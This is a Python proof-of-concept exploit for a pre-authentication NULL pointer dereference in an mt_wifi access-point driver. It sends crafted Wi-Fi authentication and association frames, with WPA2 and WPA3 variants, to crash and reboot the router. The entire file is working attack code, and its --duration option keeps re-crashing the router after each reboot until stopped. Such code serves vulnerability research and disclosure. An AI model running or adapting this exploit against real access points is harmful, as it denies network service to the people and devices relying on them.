#!/usr/bin/env python3
"""NULL pointer dereference in build_owe_dh_ie(), reachable before authentication. THE ACCESS POINT REBOOTS.

No passphrase. OWE does not have to be configured on the access point.
  --form wpa2  (network with WPA2-PSK enabled)  2 frames:
        Open System authentication; association request with RSN AKM list {PSK, OWE} and no Diffie-Hellman element.
  --form wpa3  (WPA3-SAE only, PMF required)    3 frames:
        Open System authentication; association request with RSN AKM list {SAE, OWE} (refused, but the OWE bit stays
        on the record); association request with RSN {SAE} and a WPS element (accepted because of the WPS element).
  --duration T  keep crashing the router: 'inf' (nonstop until Ctrl-C — what run.py's menu sends when
        you press Enter at its attack-time prompt) or a number of seconds. The sequence is repeated
        until the router's beacons stop, a banner announces THE ROUTER HAS CRASHED at that moment,
        the reboot is watched, and the router is crashed again the moment it comes back — until the
        time runs out or you press Ctrl-C. Without --duration: one attempt, then 12 s of beacon
        watching (the single-shot proof the automatic full check uses).
Expected kernel log:  Unable to handle kernel NULL pointer dereference ... pc : build_owe_dh_ie+0x3c/0x118 [mt_wifi]
"""
import sys, time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def send_sequence(air, a):
    """One complete crash attempt: Open System authentication, then the association request(s)
    whose missing Diffie-Hellman element triggers the NULL dereference."""
    ssid = a.ssid.encode(); sta = d.mac(a.sta)
    A.say('authentication status', A.open_auth(air, sta))
    if a.form == 'wpa2':
        air.send(d.assoc_req(air.bssid, sta, ssid, d.rsn([d.AKM_PSK, d.AKM_OWE], 0) + d.TAIL), 'association request {PSK, OWE}')
    else:
        r = A.associate(air, sta, ssid, d.rsn([d.AKM_SAE, d.AKM_OWE], d.PMF_REQUIRED), capab=0x0431, seq=0x20, what='association request {SAE, OWE}')
        A.say('first association request:', 'no response seen' if r is None else 'status %d (a refusal is expected)' % r[0])
        air.send(d.assoc_req(air.bssid, sta, ssid, d.rsn(d.AKM_SAE, d.PMF_REQUIRED) + d.WSC_MIN, capab=0x0431, seq=0x30), 'association request {SAE} + WPS element')


def main():
    p = A.base_parser(__doc__)
    p.add_argument('--form', choices=('wpa2', 'wpa3'), required=True)
    p.add_argument('--confirm-crash', action='store_true', help='required: confirms that rebooting the access point is intended')
    p.add_argument('--duration', metavar='T', default=None,
                   help="keep crashing the router until Ctrl-C ('inf' / 'forever') or for T seconds; a banner\n"
                        "announces THE ROUTER HAS CRASHED the moment its beacons stop, and it is crashed again\n"
                        "after every reboot. Without --duration: one attempt, then 12 s of beacon watching")
    a = p.parse_args()
    if not (a.confirm_crash or a.dry_run): sys.exit('this proof reboots the access point; pass --confirm-crash to run it')
    loop = a.duration is not None
    duration = A.parse_loop_duration(a.duration) if loop else None
    air = A.Air(a); air.listen()
    if loop:
        A.crash_loop(air, duration, lambda: send_sequence(air, a))
    else:
        send_sequence(air, a)
        A.say('last frame sent; watching beacons for 12 s')
        age = air.watch_beacons(12)
        if age is not None: print('RESULT:', 'beacons STOPPED (last one %.0f s ago): the access point is down' % age if age > 5 else 'access point still beaconing')
    air.close()


if __name__ == '__main__':
    main()
